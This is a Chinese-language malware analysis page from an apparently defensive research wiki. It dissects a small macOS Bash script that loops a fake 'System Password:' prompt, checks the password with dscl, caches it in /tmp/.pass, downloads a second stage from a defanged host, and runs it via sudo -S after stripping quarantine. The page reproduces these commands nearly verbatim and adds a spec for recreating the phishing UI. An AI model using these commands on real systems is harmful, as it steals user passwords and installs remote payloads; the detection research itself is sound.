---
title: "[sample] MacStealer_TerminalDsclPwdLoop_d8740546（445字节终端死循环System Password假提示+dscl实时验密+sudo静默提权）"
category: 密码框诱导
platform: macOS
family: MacStealer-TerminalPwdPhish
sha256: d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2
archive_sha256: 901f07507b31405ca725fa8e015002a046cc0c80dc7178b349e3f3d10fe4955d
first_seen: 2025-2026
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\d874054687ce5bf9\\inner_extracted\\d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.zip"
attack_surface: ["macos_fake_sudo_terminal_prompt", "credential_harvest_and_stage_fetch"]
coercion_mechanisms: ["interactive_fake_sudo_password_loop", "live_dscl_credential_validation"]
evasion_techniques: ["xattr_quarantine_bypass", "sudo_stdin_privilege_escalation", "plaintext_tmp_credential_cache"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, MacStealer-TerminalPwdPhish]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A：ArkUI 终端风格假系统密码框（Terminal/Shell 样式组件 + 死循环重试），模拟 `System Password:` 提示逐字文案；由于鸿蒙 PC 无 dscl，可用本地认证/PIN 校验桩模拟「实时验密」逻辑，失败回显 `Incorrect password! Try again.`；验证通过后模拟「凭口令静默提权去隔离→拉取二阶段」链路（对应鸿蒙侧应用侧载安装与安全拦截绕过演示）。"
---
# [sample] MacStealer_TerminalDsclPwdLoop_d8740546（445字节终端死循环System Password假提示+dscl实时验密+sudo静默提权）

> **一句话核心结论**：仅 445 字节的极简高危 Bash 脚本：完全放弃 GUI `osascript` 弹窗，改在终端内用 `while true` 死循环打印仿 `sudo` 提示 `System Password: `，实时调用 `dscl . -authonly` 校验用户输入直到正确，将明文密码写入 `/tmp/.pass` 后用 `sudo -S` 静默运行远端载荷 `putuartana[.]com/ftwo/update`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2` |
| 威胁家族 / 平台 | **MacStealer-TerminalPwdPhish** / macOS |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密]] |
| 归档内文件名 / 体积 | `d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh` / `445` 字节 |
| 载荷形态 / 签名链 | `Script/Text` / `无签名/脚本` (`id=N/A`) |
| 静态行为特征命中 | `dscl_pwd_verify, quarantine_bypass, remote_stage_fetch, sudo_stdin_privesc` |
| 本地样本实体路径 | [d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d874054687ce5bf9/inner_extracted/d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\d874054687ce5bf9\inner_extracted\d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh`) |

## 2. 实测逆向证据与攻击手法剖析

- **绕过 GUI 弹窗监控的 CLI 密码框诱骗**：传统仅监控 `osascript`/`AppKit` 弹窗的检测器对此脚本完全盲视——它在受害者已打开的 Terminal 中伪装系统口令提示，以 `dscl . -authonly "$username" "$password"` 确保密码 100% 真实后才跳出循环。
- **明文缓存与无缝 root 提权**：验密成功后将口令落盘 `/tmp/.pass`，随即下载 `hxxps://putuartana[.]com/ftwo/update`、清除隔离属性并以 `sudo -S` 无弹窗提权执行。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 445 字节脚本直接包含 `while true` + `dscl . -authonly` + `/tmp/.pass` + `sudo -S` 四件套 | **直接命中** |
| `HSDR` | 监测交互式 Shell 调用 `dscl . -authonly` 校验口令、写入 `/tmp/.pass` 及管道 `sudo -S` | **直接命中** |
| `3B-Agent` | 在上游网页诱导打开终端粘贴命令阶段即前置截断 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_terminal_fake_password_prompt`, `macos_sudo_privesc`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`infinite_terminal_system_password_loop`, `live_dscl_password_verification`
- **对抗规避手法（`evasion_techniques`）**：`cli_prompt_evading_gui_dialog_monitors`, `plaintext_tmp_pass_cache`, `quarantine_bypass`, `sudo_stdin_privesc`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 445 字节明文 Bash 完整可读，凭证循环、xattr 清除与 sudo 管道都是显式命令字节，SG 可以完整覆盖。
- **落盘二进制精确校验**：`SHA-256 = d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d874054687ce5bf9/inner_extracted/d8740546_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：这个 445 字节的 Bash 脚本在终端里用 `while true` 反复输出仿 sudo 的 `System Password: ` 提示，并调用 `dscl . -authonly` 实时校验输入，直到用户输入正确为止；这属于交互式凭证诱骗，而不是静默投递。验密成功后，脚本把明文密码写入 `/tmp/.pass`，再用 `curl` 下载 `hxxps://putuartana[.]com/ftwo/update`，并以 `sudo -S` 结合 `xattr -c` 清除隔离属性后执行。由于远端载荷的字节不在 ground_truth 中，把它归属为某个具体窃密家族仍然只是外推。

**本地磁盘实测证据锚点**：
- 445 字节明文 Bash（magic `23212f62`），在 `while true` 中循环执行 `echo -n "System Password: "` 与 `read password`。
- 以 `dscl . -authonly "$username" "$password"` 实时验密，失败回显 `Incorrect password! Try again.`，成功后执行 `echo -n "$password" > /tmp/.pass`。
- 执行 `curl -o /tmp/update hxxps://putuartana[.]com/ftwo/update`，随后以 `echo "$password" | sudo -S xattr -c /tmp/update` 清除隔离属性，并执行 `chmod +x` 启动载荷。

**自查纠偏记录（较旧版报告修正项）**：
- 远端 `/tmp/update` 的内容不在 ground_truth 中，MD 冠名『MacStealer 窃密器』属于外推，实为内容未知的下载载荷。
- MD 的『假密码弹窗』应精确表述为终端行内仿 sudo 提示符，而非 GUI 模态密码框。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A：ArkUI 终端风格假系统密码框（Terminal/Shell 样式组件 + 死循环重试），模拟 `System Password:` 提示逐字文案；由于鸿蒙 PC 无 dscl，可用本地认证/PIN 校验桩模拟「实时验密」逻辑，失败回显 `Incorrect password! Try again.`；验证通过后模拟「凭口令静默提权去隔离→拉取二阶段」链路（对应鸿蒙侧应用侧载安装与安全拦截绕过演示）。
- **界面诱骗规格（UI 复现要素）**：窗口载体：Terminal 终端窗口（可选择无 GUI 弹窗，直接以脚本终端交互呈现；样本原始文件名为 cleaner，可伪装成「系统清理/更新工具」运行）。标题/图标伪装：终端标题建议伪装为系统更新或清理工具；不涉及 App 图标欺骗。逐字诱骗文案 [实测字节]：提示行 `System Password: `（注意提示符后有一个空格，无换行），用户输入后回显换行；验证失败时输出 `Incorrect password! Try again.` 并立即再次弹出 `System Password: `。按钮设计：无按钮，回车提交；`while true` 死循环强制重试，直到 dscl 认证成功才跳出——给用户「这是系统在验密」的心理暗示，实际是脚本在本地穷举套取真实登录口令。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 445 字节 bash 脚本，原始文件名 `cleaner`，伪装成系统清理/更新工具，由用户（或终端粘贴指令）在 Terminal 中直接执行 `bash`，入口即终端交互，无 Mach-O 载体。
- Step 2 (身份伪装/绕过): 以 `whoami` 取得当前用户名，营造「系统正在校验本机账户」的假象；脚本无签名、无弹窗，完全依赖终端口吻冒充系统提示，规避 Gatekeeper 层面检测（纯脚本，不触发 Mach-O 校验）。
- Step 3 (诱骗界面与交互): `while true` 死循环不断输出 `System Password: ` 并用 `read password` 读取明文口令；用 `dscl . -authonly "$username" "$password"` 实时真实验证口令，失败即回显 `Incorrect password! Try again.` 继续索要，成功则 `echo -n "$password" > /tmp/.pass` 明文落盘后 break。
- Step 4 (关键系统API/命令调用): `curl -o /tmp/update hxxps://putuartana[.]com/ftwo/update` 拉取二阶段载荷到 /tmp；`echo "$password" | sudo -S xattr -c /tmp/update` 用套取到的口令管道式静默提权并清除 quarantine 扩展属性（绕过 Gatekeeper 隔离标记）；`chmod +x /tmp/update` 授权执行。
- Step 5 (窃密/持久化/外传): 口令留存于 `/tmp/.pass`（纯文本缓存），并通过 `sudo -S` 直接复用；随后执行 `/tmp/update` 进入二阶段（`deep_gt` 未包含该下载体，实际窃密/外传行为无法静态确认，按家族命名 MacStealer 推断为信息窃取载荷，属于静态不可见部分）。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- 死循环假提示实测字节：`while true; do echo -n "System Password: "; read password`（445 字节脚本明文，非编译加密）
- 实时验密实测字节：`if dscl . -authonly "$username" "$password" >/dev/null 2>&1; then`，失败分支 `echo "Incorrect password! Try again."`
- 口令明文落盘实测字节：`echo -n "$password" > /tmp/.pass`
- 提权去隔离+二阶段拉取实测字节：`curl -o /tmp/update hxxps://putuartana[.]com/ftwo/update` 与 `echo "$password" | sudo -S xattr -c /tmp/update`、`chmod +x /tmp/update`、`/tmp/update`

> **静态 vs 动态边界诚实声明**：诱骗弹窗文案、dscl 实时验密、口令落盘与 sudo 管道提权/去隔离全部由 445 字节 bash 明文脚本直接证实（无编译期字符串加密，无 Mach-O/ObjC 层）；唯一静态边界是二阶段下载体 `/tmp/update` 未包含在 deep_gt 中，其具体窃密与回传行为无法由本地字节还原，仅能按家族名 MacStealer 推断，未作冒充性断言。
<!-- HARMONYOS_REPRO_END -->
